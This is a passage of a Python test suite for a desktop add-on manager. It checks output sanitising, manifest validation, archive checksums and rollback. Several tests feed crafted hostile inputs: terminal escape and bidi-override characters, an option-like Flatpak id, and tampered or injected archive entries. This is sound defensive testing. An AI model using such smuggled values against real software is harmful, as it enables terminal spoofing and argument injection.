            {"id": "u", "label": "Up\u001b[1A\u0085\u202e", "kind": "run", "cmd": "true"}]}]}))
        (folder / "addon.conf").write_bytes(b"TITLE='Loc\x1b[2K'\nDESCRIPTION='d\x07'\nBINDS='SUPER, X, exec, a\x1b[1Ab'\n")
        for verb in (("info", "loc"), ("list",)):
            with self.subTest(verb=verb):
                result = subprocess.run([str(ADDON), *verb], env=self.env, capture_output=True, text=True, timeout=60)
                self.assertClean(result.stdout + result.stderr)
                self.assertNotIn("\u202e", result.stdout)
                self.assertNotIn("\u0085", result.stdout)

    # ── NICE ──
    def test_nice_deep_json_and_flatpak_ids(self):
        out = self.install(mk(self.home / "deep.tar.gz", [("deep/portable.json", b"[" * 100000, 0o644)]))
        self.assertIn("is nested too deeply to read", out)
        self.assertNotIn("Traceback", out)
        out = self.install(mk(self.home / "deep2.tar.gz", [
            ("deep2/portable.json", json.dumps(manifest("deep2")).encode(), 0o644),
            ("deep2/menu.json", b"[" * 100000, 0o644)]))
        self.assertIn("menu.json is nested too deeply", out)
        self.assertNotIn("Traceback", out)
        out = self.install(mk(self.home / "fp.tar.gz", [
            ("fp/portable.json", json.dumps(manifest("fp")).encode(), 0o644),
            ("fp/addon.conf", b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\nFLATPAKS="--user.a.b org.x.Y"\n', 0o644)]),
            "--allow-code")
        self.assertIn("FLATPAKS has Flathub ids that aren't valid: --user.a.b", out)
        self.nothing_installed()
        self.assertIsNone(kit.FLATPAK.fullmatch("-x.a.b"))
        self.assertIsNotNone(kit.FLATPAK.fullmatch("org.x.Y"))


class Archives(Sandbox):
    """The collection archive from tools/package-core.sh, used by an unpacked Core."""

    def build(self, out):
        if not shutil.which("git") or subprocess.run(["git", "-C", str(ROOT), "rev-parse", "HEAD"],
                                                     capture_output=True).returncode:
            print("SKIP  archive build: not a git checkout", file=sys.stderr)
            self.skipTest("not a git checkout (SKIP: archive build)")
        subprocess.run(["bash", str(ROOT / "tools/package-core.sh"), str(out)], check=True,
                       capture_output=True, env={**self.env, "HOME": str(self.home)})
        return out

    def test_collection_from_archives(self):
        first = self.build(self.home / "a")
        second = self.build(self.home / "b")
        sums = sorted(first.glob("SHA256SUMS-*"))
        self.assertEqual(len(sums), 1)
        self.assertEqual(sums[0].read_text(), (second / sums[0].name).read_text(), "reproducible")
        core = next(first.glob("prime-core-*.tar.gz"))
        addons = next(first.glob(f"prime-addons-{kit.CORE_VERSION}-*.tar.gz"))
        place = self.home / "apps"
        place.mkdir()
        subprocess.run(["tar", "-xzf", str(core), "-C", str(place)], check=True)
        unpacked = next(place.glob("prime-*"))
        alone = unpacked / "layer/bin/prime-core"
        self.assertIn("No portable add-ons", self.cli("list", program=alone))
        self.assertTrue((unpacked / "docs/ADDON-DEVELOPMENT.md").is_file())
        self.assertTrue((unpacked / "examples/addons/open-in-studio/portable.json").is_file())
        self.cli("addon", "install-collection", str(addons), program=alone, ok=False)   # asks first
        out = self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
        self.assertIn("Checksum: matches", out)
        self.assertIn("Nothing is enabled", out)
        listing = self.cli("list", program=alone)
        for name in COLLECTION:
            self.assertIn(f"{name} (", listing)
        self.assertFalse((self.home / ".config/prime/addons").exists())
        self.assertEqual(self.cli("run", "coding", "files", program=alone).strip(), str(self.home))
        # The example's whole life from the unpacked Core (not a Prime Desktop: no prime-addon).
        tool(self.fake, "nemo", "exit 0")
        tool(self.fake, "blender", 'printf "blender %s\\n" "$@"')
        example = unpacked / "examples/addons/open-in-studio"
        self.cli("pack", str(example), "-o", str(self.home / "dist"), program=alone)
        self.cli("addon", "install", str(self.home / "dist/open-in-studio-1.0.0.tar.gz"), "--yes",
                 "--allow-code", program=alone)
        self.cli("addon", "enable", "open-in-studio", program=alone)
        self.assertEqual(len(self.marked()), 3)
        self.assertIn("blender --python-expr", self.cli("run", "open-in-studio", "open", "x.stl", "--preview", program=alone))
        self.cli("addon", "disable", "open-in-studio", program=alone)
        self.assertEqual(self.marked(), [])
        self.cli("addon", "remove", "open-in-studio", "--yes", program=alone)
        # again: an update of the collection keeps the previous one beside it
        self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
        self.assertTrue((unpacked / "layer/.addons-previous/gaming/portable.json").is_file())
        # A Core inside a git checkout (Prime Desktop) never replaces its own add-ons.
        self.assertIn("prime-update", self.cli("addon", "install-collection", str(addons), "--yes", ok=False))
        # A tampered archive is refused.
        bad = self.home / "bad"
        bad.mkdir()
        shutil.copy(addons, bad / addons.name)
        shutil.copy(sums[0], bad / sums[0].name)
        with open(bad / addons.name, "ab") as stream:
            stream.write(b"tampered")
        self.assertIn("isn't a readable .tar.gz archive",
                      self.cli("addon", "install-collection", str(bad / addons.name), "--yes",
                               program=alone, ok=False))
        self.assertIn("This collection contains code", out)
        # Without its SHA256SUMS the collection needs the published checksum.
        lone = self.home / "lone"
        lone.mkdir()
        shutil.copy(addons, lone / addons.name)
        self.assertIn("has no SHA256SUMS file beside it",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               program=alone, ok=False))
        self.assertIn("doesn't match the checksum you gave",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               "--sha256", "0" * 64, program=alone, ok=False))
        digest = hashlib.sha256((lone / addons.name).read_bytes()).hexdigest()
        self.assertIn("Checksum: matches the one you gave",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               "--sha256", digest, program=alone))
        # Only the official add-ons, _lib's shell helpers and PACKS.md may be in it.
        with tarfile.open(addons) as tar:
            top = tar.getnames()[0].split("/")[0]
            originals = [(m, tar.extractfile(m).read() if m.isfile() else None) for m in tar.getmembers()]
        # A readable archive that isn't the released one is refused by its checksum.
        changed = self.home / "changed"
        changed.mkdir()
        shutil.copy(sums[0], changed / sums[0].name)
        with tarfile.open(changed / addons.name, "w:gz") as tar:
            for member, data in originals:
                tar.addfile(member, io.BytesIO(data) if data is not None else None)
        self.assertIn(f"doesn't match {sums[0].name}. Don't install it.",
                      self.cli("addon", "install-collection", str(changed / addons.name), "--yes",
                               program=alone, ok=False))
        for label, extra, reason in (
                ("extra add-on", "layer/addons/evil/portable.json", "evil is not one of the official add-ons"),
                ("python helper", "layer/addons/_lib/x.py", "_lib holds only its .sh helpers"),
                ("hidden", "layer/addons/gaming/.x", "hidden files and folders are not allowed"),
                ("outside", "layer/bin/prime-core", "a collection archive holds only layer/addons")):
            with self.subTest(collection=label):
                hostile = self.home / f"hostile-{label.replace(' ', '-')}" / addons.name
                hostile.parent.mkdir()
                with tarfile.open(hostile, "w:gz") as tar:
                    for member, data in originals:
                        tar.addfile(member, io.BytesIO(data) if data is not None else None)
                    info = tarfile.TarInfo(f"{top}/{extra}")
                    info.size = 2
                    tar.addfile(info, io.BytesIO(b"{}"))
                self.assertIn(reason, self.cli("addon", "install-collection", str(hostile), "--yes", "--sha256",
                                               hashlib.sha256(hostile.read_bytes()).hexdigest(),
                                               program=alone, ok=False))
        self.assertTrue((unpacked / "layer/addons/gaming/portable.json").is_file())
        # If the new add-ons can't be put in place, the installed ones stay.
        if os.geteuid() == 0:
            print("SKIP  collection rollback: root ignores folder permissions", file=sys.stderr)
            return
        (unpacked / "layer").chmod(0o555)
        try:
            self.assertIn("the previous add-ons were restored",
                          self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                                   "--sha256", digest, program=alone, ok=False))
        finally:
            (unpacked / "layer").chmod(0o755)
        self.assertTrue((unpacked / "layer/addons/gaming/portable.json").is_file())
        self.assertEqual(list(unpacked.glob(".collection-*")), [])
        self.assertIn("gaming (", self.cli("list", program=alone))

    def test_remove_core_after_the_collection_and_an_enabled_add_on(self):
        """remove-core on a freshly extracted Core with the collection installed twice
        (so .addons-previous exists) and an add-on enabled: it leaves nothing of Core."""
        built = self.build(self.home / "a")
        place = self.home / "apps"
        place.mkdir()
        subprocess.run(["tar", "-xzf", str(next(built.glob("prime-core-*.tar.gz"))), "-C", str(place)], check=True)
        unpacked = next(place.glob("prime-*"))
        alone = unpacked / "layer/bin/prime-core"
        addons = next(built.glob("prime-addons-*.tar.gz"))
        for _ in range(2):
            self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
        self.assertTrue((unpacked / "layer/.addons-previous").is_dir())
        self.cli("create", "mine", program=alone)
        path = mk(self.home / "ow.tar.gz", [("ow/portable.json", nice("ow", menu=[{"action": "start", "label": "Ow"}]), 0o644)])
        self.cli("addon", "install", str(path), "--yes", program=alone)
        self.cli("addon", "enable", "ow", program=alone)
        self.assertTrue(self.marked())
        someone = self.data / "applications/someone-else.desktop"
        someone.write_text("[Desktop Entry]\nExec=x\n")
        preview = self.cli("remove-core", "--preview", program=alone)
        self.assertIn(f"Would remove {unpacked}", preview)
        self.assertIn("prime-addon-ow--menu-start.desktop", preview)
        self.cli("remove-core", "--yes", program=alone)
        self.assertFalse(unpacked.exists())
        self.assertEqual(self.marked(), [], "no menu entry is left pointing at the removed Core")
        self.assertEqual(list((self.home / ".local/state/prime").glob("addon-integrations/*")), [])
        self.assertTrue(someone.is_file())
        self.assertTrue((self.personal / "mine/portable.json").is_file(), "personal add-ons stay")
        self.assertTrue((self.personal / "ow/portable.json").is_file())


if __name__ == "__main__":
    unittest.main()
